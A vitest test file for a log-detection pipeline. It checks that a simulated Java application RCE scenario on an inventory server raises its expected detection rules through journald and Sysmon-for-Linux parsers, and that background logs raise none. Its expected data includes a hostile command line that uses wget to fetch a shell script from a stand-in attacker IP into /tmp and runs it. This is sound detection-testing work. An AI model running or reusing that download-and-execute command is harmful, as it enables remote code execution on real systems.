/**
 * The inventory server `app-01` (S15): loggen's journal through the `journald` parser and
 * the detector. The `java-app-rce` scenario raises each of its expected rules and the
 * background raises no alert at any level, small and full. The same Sysmon events read as
 * the syslog lines rsyslog would write (`sysmon_linux`) raise the same rules. And the
 * processes the JVM starts do not fire SigmaHQ's rule for children of Java, because Sysmon
 * for Linux logs them without their parent (microsoft/SysmonForLinux#253).
 */
import { join } from 'node:path';
import type { NormalizedEvent } from '@centinela/shared';
import { describe, expect, it } from 'vitest';
import { generate, type GeneratedLine } from '../../../loggen/src/index.js';
import { createDetector, loadRuleSet } from '../../src/detection/index.js';
import { journaldParser } from '../../src/parsers/journald.js';
import { sysmonLinuxParser } from '../../src/parsers/sysmon-linux/index.js';
import type { Parser } from '../../src/pipeline/types.js';
import { repoRoot } from '../../src/paths.js';

const rulesDir = join(repoRoot, 'rules');
const RECEIVED_AT = new Date('2026-10-26T00:00:00Z');
const ruleNames = new Map(
  loadRuleSet(rulesDir).rules.map(({ meta }) => [
    meta.id,
    meta.name ??
      meta.path
        .split('/')
        .pop()
        ?.replace(/\.yml$/, '') ??
      meta.id,
  ]),
);
const JAVA_RULE = 'proc_creation_lnx_susp_java_children';

function toEvent(parser: Parser, text: string, index: number): NormalizedEvent {
  const parsed = parser.parse(text, {
    source: parser.source,
    host: 'unknown',
    receivedAt: RECEIVED_AT,
    timezone: 'America/Lima',
  });
  if (!parsed.ok) throw new Error(`rejected: ${parsed.reason}: ${text.slice(0, 200)}`);
  return {
    ...parsed.event,
    id: `01930f6e-8a4b-7c2d-9e1f-${index.toString(16).padStart(12, '0')}`,
    ingestedAt: RECEIVED_AT.toISOString(),
  };
}

interface Hit {
  line: GeneratedLine;
  event: NormalizedEvent;
  rule: string;
  level: string;
}

/** Events in time order through a fresh detector; every rule each one fires. */
function detect(items: Array<{ line: GeneratedLine; event: NormalizedEvent }>): Hit[] {
  const sorted = [...items].sort((a, b) => Date.parse(a.event.ts) - Date.parse(b.event.ts));
  const detector = createDetector({ rulesDir });
  return sorted.flatMap(({ line, event }) =>
    detector.process(event).map((candidate) => ({
      line,
      event,
      rule: ruleNames.get(candidate.rule.id) ?? candidate.rule.id,
      level: candidate.rule.level,
    })),
  );
}

function appRun(small: boolean) {
  const result = generate({
    seed: 42,
    days: 3,
    startMs: Date.parse('2026-10-20T00:00:00Z'),
    small,
  });
  const lines = result.lines.filter((l) => l.host === 'app-01');
  const items = lines.map((line, i) => ({ line, event: toEvent(journaldParser, line.text, i) }));
  return { result, lines, items, hits: detect(items) };
}

describe.each([
  ['small', true],
  ['default 3-day', false],
])('app-01, %s sample, through the journald parser and the detector', (_label, small) => {
  const run = appRun(small);

  it('raises every expected rule of java-app-rce on its own events', () => {
    const truth = run.result.groundTruth.scenarios.find((s) => s.id === 'java-app-rce');
    expect(truth?.expected.length).toBe(7);
    const missing = (truth?.expected ?? []).filter(
      (rule) => !run.hits.some((h) => h.line.scenario === 'java-app-rce' && h.rule === rule),
    );
    expect(missing).toEqual([]);
  });

  it('raises nothing from the background, at any level', () => {
    const background = run.lines.filter((l) => l.scenario === null);
    expect(background.length).toBeGreaterThan(small ? 100 : 2_500);
    const fired = run.hits
      .filter((h) => h.line.scenario === null)
      .map((h) => `${h.level} ${h.rule}`);
    expect(fired).toEqual([]);
  });
});

describe('app-01: what the processes the JVM starts look like to the rules', () => {
  const run = appRun(true);
  const fromJvm = run.items.filter(
    ({ line, event }) =>
      line.scenario === 'java-app-rce' &&
      event.action === 'process_start' &&
      event.fields.ParentProcessGuid === '{00000000-0000-0000-0000-000000000000}',
  );

  it('logs them with their parent fields empty, as Sysmon for Linux does', () => {
    expect(fromJvm.map(({ event }) => event.fields.CommandLine)).toEqual([
      '/bin/sh -c id',
      'id',
      '/bin/sh -c /usr/bin/wget -q -O /tmp/.inv-cache http://203.0.113.120/k.sh; sh /tmp/.inv-cache',
      'sh /tmp/.inv-cache',
    ]);
    for (const { event } of fromJvm) {
      expect(event.fields).toMatchObject({ ParentImage: '-', ParentCommandLine: '-' });
      expect(event.fields).not.toHaveProperty(['process.parent.executable']);
    }
  });

  it('so the rule for children of Java fires on none of them, though it would on a resolved parent', () => {
    expect(run.hits.filter((h) => h.rule === JAVA_RULE)).toEqual([]);
    const resolved = fromJvm.map(({ line, event }) => ({
      line,
      event: {
        ...event,
        fields: {
          ...event.fields,
          ParentImage: '/usr/lib/jvm/java-17-openjdk-amd64/bin/java',
          ParentCommandLine: '/usr/bin/java -jar /opt/inventario/inventario.jar',
        },
      },
    }));
    // The two shells the request threads start; `id` and `sh /tmp/...` name no shell or
    // downloader the rule looks for.
    expect(
      detect(resolved)
        .filter((h) => h.rule === JAVA_RULE)
        .map((h) => h.event.fields.CommandLine),
    ).toEqual([
      '/bin/sh -c id',
      '/bin/sh -c /usr/bin/wget -q -O /tmp/.inv-cache http://203.0.113.120/k.sh; sh /tmp/.inv-cache',
    ]);
  });
});

describe('app-01: the same Sysmon events as syslog lines', () => {
  it('raise the same rules through the sysmon_linux parser as through journald', () => {
    const run = appRun(true);
    const sysmon = run.lines.filter(
      (l) => (JSON.parse(l.text) as Record<string, string>).SYSLOG_IDENTIFIER === 'sysmon',
    );
    expect(sysmon.length).toBeGreaterThan(50);
    const asSyslog = sysmon.map((line, i) => {
      const entry = JSON.parse(line.text) as Record<string, string>;
      const sent = new Date(Number(entry._SOURCE_REALTIME_TIMESTAMP) / 1000).toISOString();
      const text = `${sent} ${entry._HOSTNAME ?? ''} sysmon: ${entry.MESSAGE ?? ''}`;
      return { line, event: toEvent(sysmonLinuxParser, text, i) };
    });
    const asJournal = sysmon.map((line, i) => ({
      line,
      event: toEvent(journaldParser, line.text, i),
    }));
    const fired = (hits: Hit[]) => hits.map((h) => `${h.event.ts} ${h.rule}`);
    const fromSyslog = fired(detect(asSyslog));
    expect(fromSyslog.length).toBeGreaterThan(5);
    expect(fromSyslog).toEqual(fired(detect(asJournal)));
  });
});
